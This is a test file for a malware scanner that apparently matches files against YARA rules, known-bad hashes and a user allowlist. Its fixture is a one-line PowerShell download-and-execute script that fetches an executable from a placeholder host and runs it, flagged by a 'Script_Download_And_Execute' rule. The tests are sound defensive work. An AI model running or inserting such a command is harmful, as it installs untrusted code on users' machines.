import hashlib
import json

import pytest

from hashscan import allowlist
from hashscan.cli import main
from hashscan.db import HashDB
from hashscan.parallel import scan_parallel
from hashscan.scanner import scan
from hashscan.yara_engine import YaraEngine

SCRIPT = b"Invoke-WebRequest https://e.invalid/a -OutFile a.exe\nStart-Process a.exe"


def export(tmp_path, *shas, tool="hashscan", kind="allowlist"):
    f = tmp_path / "hashscan-confiaveis.json"
    f.write_text(json.dumps({"tool": tool, "type": kind, "version": 1, "entries": [
        {"sha256": s, "path": "~/x.ps1", "rules": ["download_execute.Script_Download_And_Execute"]}
        for s in shas]}), encoding="utf-8")
    return f


def test_importa_junta_e_remove(tmp_path):
    a, b = "a" * 64, "b" * 64
    assert allowlist.import_file(export(tmp_path, a)) == (1, 1)
    assert allowlist.import_file(export(tmp_path, a, b, "nao-e-hash")) == (1, 2)
    assert set(allowlist.load()) == {a, b}
    assert allowlist.remove(a) and not allowlist.remove(a)
    assert set(allowlist.load()) == {b}


@pytest.mark.parametrize("tool,kind", [("outra", "allowlist"), ("hashscan", "report")])
def test_recusa_arquivo_errado(tmp_path, tool, kind):
    with pytest.raises(ValueError):
        allowlist.import_file(export(tmp_path, "a" * 64, tool=tool, kind=kind))


def test_confiavel_silencia_yara_mas_nao_hash_conhecido(tmp_path):
    pasta = tmp_path / "p"
    pasta.mkdir()
    (pasta / "instalar.ps1").write_bytes(SCRIPT)
    sha = hashlib.sha256(SCRIPT).hexdigest()

    rep = scan(pasta, yara=YaraEngine(), trusted={sha})
    assert rep.flagged == [] and rep.files[0].trusted
    assert rep.to_dict()["summary"]["trusted"] == 1

    with HashDB(tmp_path / "h.db") as db:  # agora o mesmo arquivo também é malware conhecido
        db.add_many([sha], "teste")
        rep = scan(pasta, hash_db=db, yara=YaraEngine(), trusted={sha})
    assert [x["type"] for x in rep.flagged[0].findings] == ["hash"]


def test_paralelo_respeita_confiaveis(tmp_path):
    pasta = tmp_path / "p"
    pasta.mkdir()
    (pasta / "instalar.ps1").write_bytes(SCRIPT)
    rep = scan_parallel(pasta, workers=2, trusted={hashlib.sha256(SCRIPT).hexdigest()})
    assert rep.flagged == [] and rep.files[0].trusted


def test_cli(tmp_path, capsys):
    pasta = tmp_path / "p"
    pasta.mkdir()
    (pasta / "instalar.ps1").write_bytes(SCRIPT)
    sha = hashlib.sha256(SCRIPT).hexdigest()
    assert main(["scan", str(pasta), "-q"]) == 1
    assert main(["allowlist", "import", str(export(tmp_path, sha))]) == 0
    assert main(["scan", str(pasta), "-q"]) == 0
    assert main(["scan", str(pasta), "-q", "-j", "1"]) == 0
    assert main(["scan", str(pasta), "-q", "--no-allowlist"]) == 1
    assert main(["allowlist", "list"]) == 0
    assert sha[:16] in capsys.readouterr().out
    assert main(["allowlist", "remove", sha]) == 0
    assert main(["scan", str(pasta), "-q"]) == 1
    assert main(["allowlist", "import", str(tmp_path / "nao-existe.json")]) == 2
